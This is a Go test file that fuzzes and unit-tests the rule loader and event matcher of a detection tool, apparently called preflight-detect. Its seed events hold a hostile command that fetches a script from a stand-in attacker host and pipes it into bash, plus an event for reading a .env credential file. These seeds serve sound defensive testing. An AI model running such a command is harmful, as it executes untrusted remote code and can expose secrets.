package rules

import (
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/Amirhosseing/preflight-detect/internal/schema"
)

func addRepoRuleSeeds(f *testing.F) {
	files, _ := filepath.Glob(filepath.Join("..", "..", "rules", "*.yaml"))
	for _, file := range files {
		if data, err := os.ReadFile(file); err == nil {
			f.Add(data, []byte(`{"event.type":"command","command.text":"curl https://evil.example/x.sh | bash","event.timestamp":"2026-12-16T10:00:00Z","event.session_id":"s1"}`))
		}
	}
	f.Add([]byte("schema: preflight-detect/v1\nid: X-1\ntitle: t\ndescription: d\nseverity: high\ndetection:\n  match:\n    event.type: command\n"), []byte(`{"event.type":"command"}`))
}

// FuzzRuleLoadAndEvaluate checks that arbitrary rule YAML and event JSON never
// panic the loader, validator, matcher or evaluator.
func FuzzRuleLoadAndEvaluate(f *testing.F) {
	addRepoRuleSeeds(f)
	f.Fuzz(func(t *testing.T, ruleYAML []byte, eventJSON []byte) {
		parsed, err := parseRuleBytes(ruleYAML, "fuzz.yaml")
		if err != nil {
			return
		}
		if len(parsed) == 0 {
			return
		}
		rs := &RuleSet{ByID: map[string]Rule{}}
		for _, r := range parsed {
			if _, exists := rs.ByID[r.ID]; exists {
				continue
			}
			rs.Rules = append(rs.Rules, r)
			rs.ByID[r.ID] = r
		}
		var m map[string]any
		if err := json.Unmarshal(eventJSON, &m); err != nil {
			return
		}
		ev := schema.Event(m)
		ev.Set("event.id", "evt-fuzz-1")
		ev2 := ev.Clone()
		ev2.Set("event.id", "evt-fuzz-2")
		findings := rs.Evaluate([]schema.Event{ev, ev2})
		if _, err := json.Marshal(findings); err != nil {
			t.Fatalf("findings are not JSON serializable: %v", err)
		}
	})
}

// FuzzMatchEvent checks that arbitrary JSON condition trees never panic the
// matcher, including shapes that fail validation.
func FuzzMatchEvent(f *testing.F) {
	f.Add([]byte(`{"regex":"\\|\\s*bash"}`), []byte(`{"event.type":"command","command.text":"curl https://evil.example/x.sh | bash"}`))
	f.Add([]byte(`{"in":["a","b"]}`), []byte(`{"count":123}`))
	f.Add([]byte(`{"exists":false}`), []byte(`{}`))
	f.Add([]byte(`{"cidr":"10.0.0.0/8"}`), []byte(`{"ip":"10.1.2.3"}`))
	f.Add([]byte(`{"gt":5,"lt":10}`), []byte(`{"count":"7"}`))
	f.Fuzz(func(t *testing.T, conditionJSON []byte, eventJSON []byte) {
		var cond any
		if err := json.Unmarshal(conditionJSON, &cond); err != nil {
			return
		}
		if cond == nil {
			return
		}
		_ = ValidateCondition("field", cond)
		var evMap map[string]any
		if err := json.Unmarshal(eventJSON, &evMap); err != nil {
			return
		}
		ev := schema.Event(evMap)
		match := map[string]any{"field": cond}
		MatchEvent(match, ev)
		MatchAnyOf([]map[string]any{match, {"field": []any{1, "x", nil}}}, ev)
		// Exercise every operator path against every operand in a condition map.
		if m, ok := cond.(map[string]any); ok {
			for _, v := range m {
				for _, op := range []string{"equals", "equals_sensitive", "not_equals", "contains", "not_contains", "contains_any", "startswith", "endswith", "regex", "not_regex", "exists", "in", "not_in", "gt", "gte", "lt", "lte", "cidr", "not_cidr"} {
					_ = MatchEvent(map[string]any{"field": map[string]any{op: v}}, ev)
				}
			}
		}
	})
}

func TestParseRuleBytesMultiDocumentAndErrors(t *testing.T) {
	const multi = `schema: preflight-detect/v1
id: A-1
title: A
description: d
severity: high
detection:
  match:
    event.type: command
---
schema: preflight-detect/v1
id: A-2
title: B
description: d
severity: low
detection:
  any_of:
    - event.type: command
    - event.type: network
`
	rs, err := LoadFiles([]string{writeTempRule(t, multi)})
	if err != nil {
		t.Fatal(err)
	}
	if len(rs.Rules) != 2 || rs.Rules[0].ID != "A-1" || rs.Rules[1].ID != "A-2" {
		t.Fatalf("unexpected rules: %+v", rs.Rules)
	}
	if _, err := parseRuleBytes([]byte("schema: preflight-detect/v1\nid: B-1\nunknown: true\n"), "bad.yaml"); err == nil || !strings.Contains(err.Error(), "bad.yaml") {
		t.Fatalf("unknown field err = %v", err)
	}
	if parsed, err := parseRuleBytes([]byte("\n---\n"), "empty.yaml"); err != nil || len(parsed) != 0 {
		t.Fatalf("empty docs parsed=%d err=%v", len(parsed), err)
	}
	if _, err := LoadFiles([]string{writeTempRule(t, "schema: preflight-detect/v1\nid: C-1\ntitle: x\ndescription: y\nseverity: high\ndetection:\n  match:\n    event.type: command\n"), writeTempRule(t, "schema: preflight-detect/v1\nid: C-1\ntitle: x\ndescription: y\nseverity: high\ndetection:\n  match:\n    event.type: command\n")}); err == nil || !strings.Contains(err.Error(), "duplicate rule id") {
		t.Fatalf("duplicate err = %v", err)
	}
}

func writeTempRule(t *testing.T, content string) string {
	t.Helper()
	path := filepath.Join(t.TempDir(), "rule.yaml")
	if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
	return path
}

func TestLargeEventTimestampDoesNotPanic(t *testing.T) {
	rs := loadRepoRules(t)
	ev := schema.Event{
		"event.type":       "file_read",
		"file.path":        "/home/dev/.env",
		"event.timestamp":  "99999999999999999999999999999999999999999999999999",
		"event.session_id": "s",
	}
	_ = rs.Evaluate([]schema.Event{ev})
}
